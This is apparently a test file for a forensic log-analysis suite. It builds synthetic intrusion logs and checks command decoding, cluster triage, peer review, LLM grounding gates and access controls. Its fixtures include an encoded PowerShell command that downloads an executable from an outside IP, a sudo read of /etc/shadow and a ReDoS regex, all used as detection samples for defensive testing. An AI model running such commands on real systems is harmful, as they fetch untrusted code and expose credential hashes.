"""Tests for AI Forensic Suite (Wave 1: #5 Peer Reviewer, #2 Semantic Command Analyzer,
#3 Cluster-Level Triage) with deterministic stand-in LLM + real DuckDB pipeline.

    python tests/check_ai_forensic_suite.py [repo dir] [--scratch DIR]
"""
import argparse
import base64
import json
import os
import shutil
import sys
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

ap = argparse.ArgumentParser()
ap.add_argument("repo", nargs="?", default=str(Path(__file__).resolve().parents[1]))
ap.add_argument("--scratch", default=None)
args = ap.parse_args()
scratch = Path(args.scratch or tempfile.mkdtemp(prefix="aif-check-"))
shutil.rmtree(scratch, ignore_errors=True)
(scratch / "data").mkdir(parents=True)
(scratch / "auth").mkdir(parents=True)
os.environ["DATA_DIR"] = str(scratch / "data")
os.environ["AUTH_DIR"] = str(scratch / "auth")
os.environ["TRIAGE_ENABLED"] = "0"
sys.path.insert(0, args.repo)

from fastapi.testclient import TestClient  # noqa: E402
from app.services.access import auth  # noqa: E402
from app.services.ai import cluster_triage, command_analyzer, copilot, json_call, parser_gen, peer_review, rule_optimizer  # noqa: E402
from app.services.case import projects  # noqa: E402
from app.services.findings import finding_queries, review  # noqa: E402
from app.services.ingest import custom_profiles, pipeline  # noqa: E402
from app.services.store import hashchain, storage  # noqa: E402

failures = 0


def check(name: str, ok: bool) -> None:
    global failures
    print(("  ok   " if ok else "  FAIL ") + name)
    if not ok:
        failures += 1


TZ = timezone(timedelta(hours=7))


def sshd(ts, host, pid, text):
    return f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} {host} sshd[{pid}]: {text}"


def sudo_line(ts, host, user, cmd):
    return f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} {host} sudo:   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"


def win(eid, ts, host, items, sysmon=False):
    data = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in items.items())
    t = ts.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"
    prov = ("<Provider Name='Microsoft-Windows-Sysmon' Guid='{5770385F-C22A-43E0-BF4C-06F5698FFBD9}'/>" if sysmon
            else "<Provider Name='Microsoft-Windows-Security-Auditing' Guid='{54849625-5478-4994-A5BA-3E3B0328C30D}'/>")
    chan = "Microsoft-Windows-Sysmon/Operational" if sysmon else "Security"
    return ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>" + prov +
            f"<EventID>{eid}</EventID><Version>0</Version><Level>0</Level><Task>0</Task><Opcode>0</Opcode>"
            f"<Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime='{t}'/><EventRecordID>{eid}</EventRecordID>"
            f"<Correlation/><Execution ProcessID='4' ThreadID='8'/><Channel>{chan}</Channel>"
            f"<Computer>{host}</Computer><Security/></System><EventData>{data}</EventData></Event>")


# --------------------------------------------------------------------------- 1. Unit checks: decode & normalize
ps_plain = "Invoke-WebRequest http://203.0.113.78/updater.exe -OutFile C:\\Temp\\u.exe"
ps_b64 = base64.b64encode(ps_plain.encode("utf-16-le")).decode("ascii")
dec = command_analyzer.decode_command(f"powershell.exe -NoP -w hidden -EncodedCommand {ps_b64}")
check("decode_command decodes PowerShell UTF-16LE -EncodedCommand", dec == ps_plain)

b64_utf8 = base64.b64encode(b"whoami /all").decode("ascii")
dec2 = command_analyzer.decode_command(f"[System.Convert]::FromBase64String('{b64_utf8}')")
check("decode_command decodes FromBase64String UTF-8 payload", dec2 == "whoami /all")

n1 = command_analyzer.normalize_command(r"C:\Users\alice\AppData\tmp.exe {11111111-2222-3333-4444-555555555555} 0x1a2b3c")
n2 = command_analyzer.normalize_command(r"C:\Users\bob\AppData\tmp.exe {aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee} 0x9f8e7d")
check("normalize_command collapses volatile user/GUID/hex tokens", n1 == n2)

# --------------------------------------------------------------------------- 2. Build realistic multi-customer corpus
auth.create_account("setup", "analyst@aif.test", "Analyst", "manager", "correct horse battery")
co_a = storage.create_company("Alpha Corp")["company_id"]
co_b = storage.create_company("Beta Corp")["company_id"]

# Prior project in Alpha Corp to test same-customer historical context in Cluster Triage
pj_prior = storage.create_project(co_a, "Prior Month", "analyst@aif.test")
t0 = datetime(2026, 9, 10, 2, 0, 0, tzinfo=TZ)
prior_lines = [
    sshd(t0 + timedelta(seconds=i * 4), "web01", 100 + i,
         f"Failed password for admin from 198.51.100.77 port {30000 + i} ssh2")
    for i in range(25)
]
p_prior = scratch / "prior-web01.log"
p_prior.write_text("\n".join(prior_lines) + "\n", encoding="utf-8")
cid_prior = storage.create_case("prior-web01.log", "log", p_prior.stat().st_size,
                                company_id=co_a, company_name="Alpha Corp", project=pj_prior)["case_id"]
shutil.copy(p_prior, storage.raw_path(cid_prior, "log"))
pipeline.process_case(cid_prior, storage.raw_path(cid_prior, "log"), "log")
for f in finding_queries.collapsed_findings(cid_prior):
    review.record_review(cid_prior, f["key"], "reject", "analyst@aif.test",
                         reason_code="benign_true_positive", note="monthly internet scanner")

# Main project in Alpha Corp: SSH bots + attacker compromise + Linux sudo + Windows routine/rare commands
pj = storage.create_project(co_a, "Oct Intrusion", "analyst@aif.test")
PJ = pj["project_id"]
t_main = datetime(2026, 10, 15, 3, 0, 0, tzinfo=TZ)

web_lines = []
# 4 internet SSH bots with NO auth_success -> should collapse into 1 cluster!
for bi, bot_ip in enumerate(("45.155.1.1", "45.155.1.2", "45.155.1.3", "45.155.1.4")):
    for i in range(22):
        web_lines.append(sshd(t_main - timedelta(hours=bi + 1) + timedelta(seconds=i * 3), "web01", 200 + i,
                              f"Failed password for root from {bot_ip} port {40000 + bi * 100 + i} ssh2"))
# Real attacker 198.51.100.45 fails then succeeds -> separate cluster with follow_on_auth_success=True!
for i in range(22):
    web_lines.append(sshd(t_main + timedelta(seconds=i * 3), "web01", 500 + i,
                          f"Failed password for deploy from 198.51.100.45 port {50000 + i} ssh2"))
web_lines.append(sshd(t_main + timedelta(minutes=2), "web01", 599,
                      "Accepted password for deploy from 198.51.100.45 port 50099 ssh2"))
web_lines.append(sudo_line(t_main + timedelta(minutes=3), "web01", "deploy", "/bin/cat /etc/shadow"))

p_web = scratch / "web01-auth.log"
p_web.write_text("\n".join(web_lines) + "\n", encoding="utf-8")
cid_web = storage.create_case("web01-auth.log", "log", p_web.stat().st_size,
                              company_id=co_a, company_name="Alpha Corp", project=pj)["case_id"]
shutil.copy(p_web, storage.raw_path(cid_web, "log"))
pipeline.process_case(cid_web, storage.raw_path(cid_web, "log"), "log")

# Windows XML: 4 hosts running routine baseline cmd across 6 days + 1 rare encoded PowerShell on ws01
win_events = []
for h_i in range(1, 5):
    host = f"ws0{h_i}.corp.local"
    for d in range(6):
        win_events.append(win(
            1, datetime(2026, 10, 10 + d, 9, 0, h_i, tzinfo=TZ), host,
            {"ProcessGuid": f"{{00000000-0000-0000-0000-000000000{h_i}{d}}}",
             "Image": "C:\\Windows\\System32\\svchost.exe",
             "CommandLine": "C:\\Windows\\System32\\svchost.exe -k netsvcs",
             "User": "NT AUTHORITY\\SYSTEM", "LogonId": "0x3e7"}, sysmon=True,
        ))
# Rare encoded PowerShell on ws01 + credential switch lateral logon to dc01
win_events.append(win(
    1, t_main + timedelta(minutes=5), "ws01.corp.local",
    {"ProcessGuid": "{11111111-1111-1111-1111-111111111111}",
     "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "CommandLine": f"powershell.exe -NoP -EncodedCommand {ps_b64}",
     "User": "CORP\\j.doe", "LogonId": "0x555"}, sysmon=True,
))
win_events.append(win(
    4624, t_main + timedelta(minutes=1), "ws01.corp.local",
    {"TargetUserName": "WS01$", "TargetDomainName": "CORP", "TargetLogonId": "0x100",
     "LogonType": "3", "IpAddress": "10.0.1.21", "AuthenticationPackageName": "Kerberos"},
))
win_events.append(win(
    4624, t_main + timedelta(minutes=6), "ws01.corp.local",
    {"TargetUserName": "deploy", "TargetDomainName": "CORP", "TargetLogonId": "0x101",
     "LogonType": "10", "IpAddress": "198.51.100.45", "AuthenticationPackageName": "NTLM"},
))
# Outbound from ws01 -> dc01 using NEW account adm.it WITHOUT any confirmed LSASS dump on ws01!
# AND timestamp 1 minute BEFORE inbound ws01 logon to also exercise clock_anomalies!
win_events.append(win(
    4624, t_main + timedelta(minutes=5), "dc01.corp.local",
    {"TargetUserName": "adm.it", "TargetDomainName": "CORP", "TargetLogonId": "0x201",
     "LogonType": "3", "IpAddress": "10.0.1.21", "AuthenticationPackageName": "NTLM"},
))

p_win = scratch / "win.xml"
p_win.write_text("\n".join(win_events) + "\n", encoding="utf-8")
cid_win = storage.create_case("win.xml", "log", p_win.stat().st_size,
                              company_id=co_a, company_name="Alpha Corp", project=pj)["case_id"]
shutil.copy(p_win, storage.raw_path(cid_win, "log"))
pipeline.process_case(cid_win, storage.raw_path(cid_win, "log"), "log")

# Customer B project with identical rule -> must NEVER see Customer A's review history (gotcha #40!)
pj_b = storage.create_project(co_b, "Beta Task", "analyst@aif.test")
p_b = scratch / "beta-web.log"
p_b.write_text("\n".join(prior_lines) + "\n", encoding="utf-8")
cid_b = storage.create_case("beta-web.log", "log", p_b.stat().st_size,
                            company_id=co_b, company_name="Beta Corp", project=pj_b)["case_id"]
shutil.copy(p_b, storage.raw_path(cid_b, "log"))
pipeline.process_case(cid_b, storage.raw_path(cid_b, "log"), "log")

# --------------------------------------------------------------------------- 3. Test #2 Semantic Command Analyzer
cmd_res = command_analyzer.analyze_task_commands(co_a, PJ, use_llm=False)
check(f"command_analyzer filters fleet routine baseline ({cmd_res['stats']})",
      cmd_res["stats"]["baseline_filtered"] >= 1 and cmd_res["stats"]["rare_count"] >= 2)
ps_item = next((c for c in cmd_res["commands"] if c.get("decoded_command") == ps_plain), None)
sudo_item = next((c for c in cmd_res["commands"] if "/etc/shadow" in c["sample_command"]), None)
check("command_analyzer extracts & decodes rare PowerShell -EncodedCommand with exact row_id",
      ps_item is not None and bool(ps_item["samples"]) and ps_item["samples"][0]["case_id"] == cid_win)
check("command_analyzer extracts rare Linux sudo /etc/shadow command with exact row_id",
      sudo_item is not None and bool(sudo_item["samples"]) and sudo_item["samples"][0]["case_id"] == cid_web)

# Stand-in LLM check for command_analyzer (validates MITRE filter & graceful schema)
orig_call = json_call.call_json
try:
    def _fake_cmd_llm(system, user, schema, max_tokens=2000):
        return {
            "items": [{
                "template_id": ps_item["template_id"],
                "intent_summary": "Downloads updater.exe from 203.0.113.78 via encoded PowerShell",
                "behaviour_tags": ["download_exec", "INVALID_TAG"],
                "mitre_candidates": ["T1059.001", "T999999", "NOT-AN-ID"],
                "risk_note": "Obfuscated remote download",
            }]
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_cmd_llm
    cmd_ai = command_analyzer.analyze_task_commands(co_a, PJ, use_llm=True)
    ps_ai = next(c for c in cmd_ai["commands"] if c["template_id"] == ps_item["template_id"]).get("ai")
    check("command_analyzer LLM validates behaviour_tags enum and filters bogus MITRE IDs",
          ps_ai is not None and ps_ai["behaviour_tags"] == ["download_exec"]
          and ps_ai["mitre_candidates"] == ["T1059.001"])
finally:
    json_call.call_json = orig_call

# Single-row explain (LLM off -> graceful decode)
ex_off = command_analyzer.explain_single_command(cid_win, ps_item["samples"][0]["row_id"], use_llm=True)
check("explain_single_command degrades gracefully when no LLM profile is active",
      ex_off["event"]["decoded_payload"] == ps_plain and ex_off["ai_meta"]["status"] == "off")

# --------------------------------------------------------------------------- 4. Test #3 Cluster-Level Triage
cl_res = cluster_triage.triage_clusters(co_a, PJ, use_llm=False)
check(f"cluster_triage collapses 4+ SSH bots into fewer clusters ({cl_res['stats']})",
      cl_res["stats"]["undecided_suggestions"] >= 5
      and cl_res["stats"]["clusters"] < cl_res["stats"]["undecided_suggestions"]
      and cl_res["stats"]["call_reduction_pct"] > 0)
bot_cl = next((c for c in cl_res["clusters"] if c["rid"] == "LNX-BRUTE-1" and not c["follow_on_auth_success"]), None)
atk_cl = next((c for c in cl_res["clusters"] if c["rid"] == "LNX-BRUTE-1" and c["follow_on_auth_success"]), None)
check("cluster_triage separates zero-success bots from attacker with follow-on auth_success",
      bot_cl is not None and bot_cl["size"] >= 4 and atk_cl is not None and atk_cl["size"] == 1)
check("cluster_triage attaches same-customer historical review counts",
      bot_cl is not None and (bot_cl.get("customer_history") or {}).get("benign_tp", 0) >= 1)

# Customer isolation check (gotcha #40): Beta Corp must NOT see Alpha Corp's history!
cl_beta = cluster_triage.triage_clusters(co_b, pj_b["project_id"], use_llm=False)
check("cluster_triage enforces customer isolation (Beta sees zero Alpha history)",
      all(c.get("customer_history") is None for c in cl_beta["clusters"]))

# Grounding gate check on cluster_triage LLM output
try:
    def _fake_cl_llm(system, user, schema, max_tokens=2000):
        return {
            "clusters": [{
                "cluster_id": bot_cl["cluster_id"],
                "summary": "Repeated SSH failures from 45.155.1.1 and invented 9.9.9.9.",
                "attack_indicators": "Multiple sources",
                "benign_indicators": "No successful sign-in",
                "check_next": "Confirm firewall block",
            }]
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_cl_llm
    cl_ai = cluster_triage.triage_clusters(co_a, PJ, use_llm=True)
    bot_ai = next(c for c in cl_ai["clusters"] if c["cluster_id"] == bot_cl["cluster_id"]).get("ai")
    check("cluster_triage grounding gate catches ungrounded IP 9.9.9.9",
          bot_ai is not None and "9.9.9.9" in (bot_ai.get("ungrounded_ips") or [])
          and any("9.9.9.9" in w for w in cl_ai["warnings"]))
finally:
    json_call.call_json = orig_call

# --------------------------------------------------------------------------- 5. Test #5 Adversarial Peer Reviewer
# Must refuse while undecided suggestions exist
try:
    peer_review.review_task(co_a, PJ, use_llm=False)
    check("peer_review refuses while suggestions remain undecided", False)
except ValueError:
    check("peer_review refuses while suggestions remain undecided", True)

# Decide all suggestions honestly + confirm the ws01 inbound & outbound lead events
for cid in (cid_web, cid_win):
    for f in finding_queries.collapsed_findings(cid):
        if f.get("srcip") == "198.51.100.45":
            review.record_review(cid, f["key"], "accept", "analyst@aif.test")
        else:
            review.record_review(cid, f["key"], "reject", "analyst@aif.test",
                                 reason_code="benign_true_positive", note="scanner")

from app.services.store import db  # noqa: E402
con_w = db.connect(cid_win, read_only=True)
try:
    r_in = con_w.execute("SELECT row_id FROM raw_events WHERE username = 'deploy' AND action = 'auth_success'").fetchone()[0]
    r_out = con_w.execute("SELECT row_id FROM raw_events WHERE username = 'adm.it' AND action = 'auth_success'").fetchone()[0]
finally:
    con_w.close()
review.record_events(cid_win, [int(r_in), int(r_out)], "attack", "analyst@aif.test", {"hop": "test"})

pr_det = peer_review.review_task(co_a, PJ, use_llm=False)["deterministic"]
check("peer_review deterministic check detects clock/sequence anomaly on ws01",
      any("ws01" in x["host"].lower() for x in pr_det["clock_anomalies"]))
check("peer_review deterministic check detects unexplained credential switch (deploy -> adm.it)",
      any(x["kind"] == "unexplained_credential_switch" and "adm.it" in x["detail"] for x in pr_det["causal_gaps"]))

# Grounding gate check on peer_review LLM output (ungrounded IP + step #99)
try:
    def _fake_pr_llm(system, user, schema, max_tokens=2000):
        return {
            "causal_gaps": [{"title": "Cred jump", "detail": "See step #99 and 8.8.4.4", "steps": [1, 99]}],
            "alternative_hypotheses": [{"hypothesis": "Admin test", "counter_evidence_needed": "Ticket"}],
            "verification_questions": ["Was clock synced on ws01?"],
            "scope_limitations_prose": "No network firewall log was uploaded.",
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_pr_llm
    pr_ai = peer_review.review_task(co_a, PJ, use_llm=True)
    check("peer_review LLM grounding gate strips out-of-range step #99 and warns on ungrounded IP 8.8.4.4",
          pr_ai["ai"]["causal_gaps"][0]["steps"] == [1]
          and any("8.8.4.4" in w for w in pr_ai["warnings"])
          and any("#99" in w for w in pr_ai["warnings"]))
finally:
    json_call.call_json = orig_call

# --------------------------------------------------------------------------- 6. API Routes & Auth
with TestClient(__import__("app.main", fromlist=["app"]).app) as c:
    base = f"/api/companies/{co_a}/projects/{PJ}/ai"
    check("unauthenticated POST /ai/peer-review -> 401",
          c.post(base + "/peer-review").status_code == 401)
    check("sign in as analyst",
          c.post("/api/auth/login", json={"email": "analyst@aif.test", "password": "correct horse battery"}).status_code == 200)
    check("POST /ai/peer-review -> 200", c.post(base + "/peer-review", json={"use_llm": False}).status_code == 200)
    check("POST /ai/commands -> 200", c.post(base + "/commands", json={"use_llm": False}).status_code == 200)
    check("POST /ai/commands bad limit -> 400", c.post(base + "/commands", json={"limit": 999}).status_code == 400)
    check("POST /ai/clusters -> 200", c.post(base + "/clusters", json={"use_llm": False}).status_code == 200)
    check("POST /cases/{id}/ai/explain-command -> 200",
          c.post(f"/api/cases/{cid_win}/ai/explain-command",
                 json={"row_id": ps_item["samples"][0]["row_id"], "use_llm": False}).status_code == 200)
    check("POST /cases/{id}/ai/explain-command bad row_id -> 400",
          c.post(f"/api/cases/{cid_win}/ai/explain-command", json={"row_id": -5}).status_code == 400)
    check("POST /ai/peer-review on unknown task -> 404",
          c.post(f"/api/companies/{co_a}/projects/pj-000000000000/ai/peer-review").status_code == 404)

# --------------------------------------------------------------------------- 7. Wave 2: #6 Rule & Filter Optimizer
opt = rule_optimizer.optimize_rule(co_a, "LNX-BRUTE-1", use_llm=False)
check(f"rule_optimizer finds safe zero-TP-loss exclusion candidates ({len(opt['proposals'])})",
      opt["summary"]["tp_groups"] >= 1 and opt["summary"]["benign_tp_groups"] >= 4
      and any(p["dry_run"]["safe"] and p["dry_run"]["tp_preserved_pct"] == 100.0
              and p["dry_run"]["noise_eliminated"] >= 4 for p in opt["proposals"]))

# Stand-in LLM proposing an UNSAFE filter that would hide the accepted attacker IP -> dry-run MUST mark safe=False!
try:
    def _fake_opt_llm(system, user, schema, max_tokens=1400):
        return {
            "analysis": "Exclude attacker IP by mistake",
            "filters": [
                {"field": "srcip", "op": "equals", "values": ["198.51.100.45"], "rationale": "bad suggestion"},
            ],
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_opt_llm
    opt_ai = rule_optimizer.optimize_rule(co_a, "LNX-BRUTE-1", use_llm=True)
    bad_flt = next((p for p in opt_ai["proposals"] if "198.51.100.45" in p["values"]), None)
    check("rule_optimizer dry-run gate flags TP-hiding LLM filter as unsafe (safe=False)",
          bad_flt is not None and bad_flt["dry_run"]["safe"] is False
          and bad_flt["dry_run"]["tp_hidden_count"] >= 1)
finally:
    json_call.call_json = orig_call

# Customer isolation: Beta Corp has no decided groups -> must see 0 Alpha proposals
opt_beta = rule_optimizer.optimize_rule(co_b, "LNX-BRUTE-1", use_llm=False)
check("rule_optimizer enforces customer isolation (Beta sees 0 Alpha data)",
      opt_beta["summary"]["tp_groups"] == 0 and opt_beta["proposals"] == [])

# --------------------------------------------------------------------------- 8. Wave 2: #4 Tool-Calling Forensic Copilot
# Deterministic walk + stand-in LLM tool-calling + unverified-hop rejection gate + hash-chained audit log
cop_det = copilot.investigate(
    co_a, PJ, {"case_id": cid_win, "key": f"WIN-AUTH-1|198.51.100.45|deploy"} if False
    else {"events": [{"case_id": cid_win, "row_id": int(r_in)}]},
    actor="analyst@aif.test", max_steps=4, use_llm=False,
)
check("copilot deterministic walk logs tool calls and hash-chained audit trail",
      len(cop_det["trace"]) >= 1
      and hashchain.verify(copilot._audit_path(co_a, PJ))["intact"])

# Stand-in LLM invoking search_events then returning 1 verified hop + 1 fabricated hop (row_id 999999)
call_seq = {"n": 0}
try:
    def _fake_cop_llm(system, user, schema, max_tokens=1600):
        call_seq["n"] += 1
        if call_seq["n"] == 1:
            return {
                "decision": "call_tool",
                "tool": "search_events",
                "arguments": {"host": "dc01", "account": "adm.it", "limit": 5},
            }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
        return {
            "decision": "finish",
            "summary": "Found lateral logon to dc01 as adm.it",
            "proposed_chain": [
                {
                    "title": "Lateral logon ws01 -> dc01 as adm.it",
                    "link": "sign-in", "from": "ws01.corp.local", "to": "dc01.corp.local",
                    "account": "adm.it", "rationale": "Verified from search_events",
                    "events": [{"case_id": cid_win, "row_id": int(r_out)}],
                },
                {
                    "title": "Hallucinated hop to 9.9.9.9",
                    "link": "connection", "from": "dc01", "to": "9.9.9.9",
                    "rationale": "Fabricated row id",
                    "events": [{"case_id": cid_win, "row_id": 999999}],
                },
            ],
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_cop_llm
    cop_ai = copilot.investigate(
        co_a, PJ, {"events": [{"case_id": cid_win, "row_id": int(r_in)}]},
        actor="analyst@aif.test", max_steps=4, use_llm=True,
    )
    check("copilot tool-calling loop keeps verified hop and drops fabricated row_id 999999",
          len(cop_ai["proposed_chain"]) == 1
          and cop_ai["proposed_chain"][0]["to"] == "dc01.corp.local"
          and any("Dropped unverified hop" in w for w in cop_ai["warnings"]))
finally:
    json_call.call_json = orig_call

# RBAC check on Wave 2 routes: analyst (not manager/admin) -> 403 on rule-optimize, 200 on investigate
auth.create_account("setup", "junior@aif.test", "Junior", "analyst", "correct horse battery")
with TestClient(__import__("app.main", fromlist=["app"]).app) as c:
    c.post("/api/auth/login", json={"email": "junior@aif.test", "password": "correct horse battery"})
    check("analyst gets 403 on POST /ai/rule-optimize (manager/admin only)",
          c.post(f"/api/companies/{co_a}/ai/rule-optimize", json={"rid": "LNX-BRUTE-1", "use_llm": False}).status_code == 403)
    check("analyst gets 200 on POST /ai/investigate",
          c.post(f"/api/companies/{co_a}/projects/{PJ}/ai/investigate",
                 json={"start": {"events": [{"case_id": cid_win, "row_id": int(r_in)}]}, "use_llm": False}).status_code == 200)
    c.post("/api/auth/login", json={"email": "analyst@aif.test", "password": "correct horse battery"})
    check("admin gets 200 on POST /ai/rule-optimize",
          c.post(f"/api/companies/{co_a}/ai/rule-optimize", json={"rid": "LNX-BRUTE-1", "use_llm": False}).status_code == 200)
    check("POST /ai/investigate bad max_steps -> 400",
          c.post(f"/api/companies/{co_a}/projects/{PJ}/ai/investigate",
                 json={"start": {"events": [{"case_id": cid_win, "row_id": int(r_in)}]}, "max_steps": 99}).status_code == 400)

# --------------------------------------------------------------------------- 9. Wave 3: #1 LLM Parser Profile Generator
# ReDoS safety guard check
try:
    custom_profiles.validate_profile({"name": "Evil", "kind": "regex", "regex": r"(?P<action>(a+)+)b"})
    check("custom_profiles rejects nested-quantifier ReDoS regex", False)
except ValueError:
    check("custom_profiles rejects nested-quantifier ReDoS regex", True)

# Upload an unstructured plain text note -> stays unreadable with 0 rows (universal_ingest.md UI-D1)
p_note = scratch / "unstructured-note.log"
p_note.write_text("Plain prose note.\nNot a log file.\nNothing structured here.\n", encoding="utf-8")
cid_note = storage.create_case("unstructured-note.log", "log", p_note.stat().st_size,
                               company_id=co_a, company_name="Alpha Corp", project=pj)["case_id"]
raw_note = storage.raw_path(cid_note, "log")
shutil.copy(p_note, raw_note)
pipeline.process_case(cid_note, raw_note, "log")
m_note = storage.load_manifest(cid_note)
check("unstructured plain prose stays unreadable with 0 rows",
      m_note["status"] == "ready" and m_note["total_rows"] == 0
      and m_note["mapping"]["basis"] == "unreadable")

# Upload a structured custom JSON-lines app log (auto-inferred under universal_ingest.md UI-D1)
custom_lines = [
    json.dumps({"event_time": f"2026-10-15T03:1{i}:00+07:00", "client_ip": "198.51.100.88",
                "server_ip": "10.0.5.5", "dest_port": "8443", "actor": "svc.api",
                "node": "api01", "event_type": "token_login", "decision": "deny"})
    for i in range(6)
]
p_cust = scratch / "custom-app.log"
p_cust.write_text("\n".join(custom_lines) + "\n", encoding="utf-8")
cid_cust = storage.create_case("custom-app.log", "log", p_cust.stat().st_size,
                               company_id=co_a, company_name="Alpha Corp", project=pj)["case_id"]
raw_cust = storage.raw_path(cid_cust, "log")
shutil.copy(p_cust, raw_cust)
pipeline.process_case(cid_cust, raw_cust, "log")
m_before = storage.load_manifest(cid_cust)
check("structured unknown custom log auto-inferred with 6 rows and basis=inferred (UI-D1)",
      m_before["status"] == "ready" and m_before["total_rows"] == 6
      and m_before["mapping"]["basis"] == "inferred")

# Draft profile + 1,000-line dry-run via stand-in LLM
try:
    def _fake_parser_llm(system, user, schema, max_tokens=1200):
        return {
            "name": "Internal API Gateway JSON",
            "kind": "json",
            "field_map": {
                "ts": "event_time", "srcip": "client_ip", "dstip": "server_ip",
                "dstport": "dest_port", "username": "actor", "hostname": "node",
                "action": "event_type", "verdict": "decision",
            },
            "rationale": "Mapped JSON keys from sample lines",
        }, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
    json_call.call_json = _fake_parser_llm
    drafted = parser_gen.draft_for_case(cid_cust, raw_cust, use_llm=True)
    dr = drafted["dry_run"]
    check("parser_gen drafts declarative JSON profile with 100% dry-run parse + valid timestamps & IPs",
          drafted["source"] == "ai" and dr["parsed_rows"] == 6 and dr["parsed_pct"] == 100.0
          and dr["ts_non_null_pct"] == 100.0 and dr["ip_valid_pct"] == 100.0 and dr["usable"] is True)
finally:
    json_call.call_json = orig_call

# Save approved profile + reprocess -> all 6 rows now loaded into raw_events!
saved_prof = custom_profiles.save_profile(co_a, drafted["dry_run"]["profile"], "analyst@aif.test", case_id=cid_cust)
storage.update_case(cid_cust, custom_profile_id=saved_prof["profile_id"])
pipeline.process_case(cid_cust, raw_cust, "log")
m_after = storage.load_manifest(cid_cust)
check("reprocess with analyst-approved custom profile ingests all 6 rows cleanly",
      m_after["status"] == "ready" and m_after["total_rows"] == 6
      and m_after["mapping"]["method"] == "custom_profile")
check("custom_profiles audit log is hash-chained and intact",
      hashchain.verify(custom_profiles._log_path(co_a))["intact"])

# API routes for parser/draft and parser/apply (incl. Closed project 409 guard!)
with TestClient(__import__("app.main", fromlist=["app"]).app) as c:
    c.post("/api/auth/login", json={"email": "analyst@aif.test", "password": "correct horse battery"})
    r_dr = c.post(f"/api/cases/{cid_cust}/parser/draft", json={"use_llm": False})
    check("POST /cases/{id}/parser/draft -> 200 with deterministic fallback",
          r_dr.status_code == 200 and r_dr.json()["dry_run"]["parsed_rows"] == 6)
    r_q = c.get("/api/ai/queue")
    check("GET /api/ai/queue -> 200 with llm, triage, ingest snapshots",
          r_q.status_code == 200 and all(k in r_q.json() for k in ("llm", "triage", "ingest")))
    r_tag_bad = c.post(f"/api/companies/{co_a}/projects/{PJ}/ai/commands/tag", json={"commands": []})
    check("POST .../ai/commands/tag rejects empty list -> 400", r_tag_bad.status_code == 400)
    try:
        def _fake_tag_llm(system, user, schema, max_tokens=1600):
            return {"items": [{
                "template_id": "C1",
                "intent_summary": "Runs whoami discovery",
                "behaviour_tags": ["discovery"],
                "mitre_candidates": ["T1033"],
                "risk_note": "Reconnaissance",
            }]}, {"status": "ok", "model": "fake-32b", "provider": "ollama"}
        json_call.call_json = _fake_tag_llm
        r_tag_ok = c.post(f"/api/companies/{co_a}/projects/{PJ}/ai/commands/tag", json={
            "commands": [{"template_id": "C1", "image": "whoami.exe", "sample_command": "whoami /all",
                          "hosts": ["WS01"], "accounts": ["alice"], "total_count": 1, "day_count": 1, "has_finding": False}],
        })
        body_tag = r_tag_ok.json()
        check("POST .../ai/commands/tag -> 200 tags batch without DuckDB re-scan",
              r_tag_ok.status_code == 200 and body_tag["tags"]["C1"]["behaviour_tags"] == ["discovery"]
              and body_tag["tags"]["C1"]["mitre_candidates"] == ["T1033"])
    finally:
        json_call.call_json = orig_call
    r_bad = c.post(f"/api/cases/{cid_cust}/parser/apply",
                   json={"profile": {"name": "Bad", "kind": "regex", "regex": r"(?P<action>(a+)+)b"}})
    check("POST /cases/{id}/parser/apply rejects ReDoS regex -> 400", r_bad.status_code == 400)
    # Close the project -> POST /parser/apply must be refused 409!
    for f in finding_queries.collapsed_findings(cid_cust):
        review.record_review(cid_cust, f["key"], "reject", "analyst@aif.test", reason_code="benign_true_positive")
    projects.close(co_a, PJ, "analyst@aif.test")
    r_closed = c.post(f"/api/cases/{cid_cust}/parser/apply", json={"profile": drafted["dry_run"]["profile"]})
    check("POST /cases/{id}/parser/apply refuses Closed task -> 409", r_closed.status_code == 409)

if not args.scratch:
    shutil.rmtree(scratch, ignore_errors=True)
print(f"\nAI FORENSIC SUITE: {'OK' if not failures else f'{failures} FAILED'}")
sys.exit(1 if failures else 0)
